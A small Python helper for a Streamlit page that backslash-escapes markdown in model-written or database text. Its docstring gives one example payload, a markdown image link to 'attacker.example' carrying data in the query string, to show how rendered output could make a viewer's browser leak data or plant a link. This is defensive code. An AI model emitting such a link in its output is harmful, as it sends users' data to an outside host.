"""Render untrusted text safely in Streamlit.

Most text on the page was written by a model (explanation, clarifying question, back-translated
question) or comes from the database. Streamlit renders `st.markdown`, `st.caption`, `st.info`
and button labels as MARKDOWN, so text like `![x](https://attacker.example/?d=...)` would make the
viewer's browser fetch an attacker's URL (an exfiltration channel), and `[click](...)` would plant
a link. (HTML is already escaped by Streamlit unless unsafe_allow_html=True, which we never set.)

`md_escape` backslash-escapes every markdown control character, so the text is shown literally.
Use it for EVERY string the page did not write itself.
"""

from __future__ import annotations

import re

_MD_SPECIAL = re.compile(r"([\\`*_{}\[\]()#+\-.!|<>~:$])")


def md_escape(text: str | None) -> str:
    return _MD_SPECIAL.sub(r"\\\1", text or "")
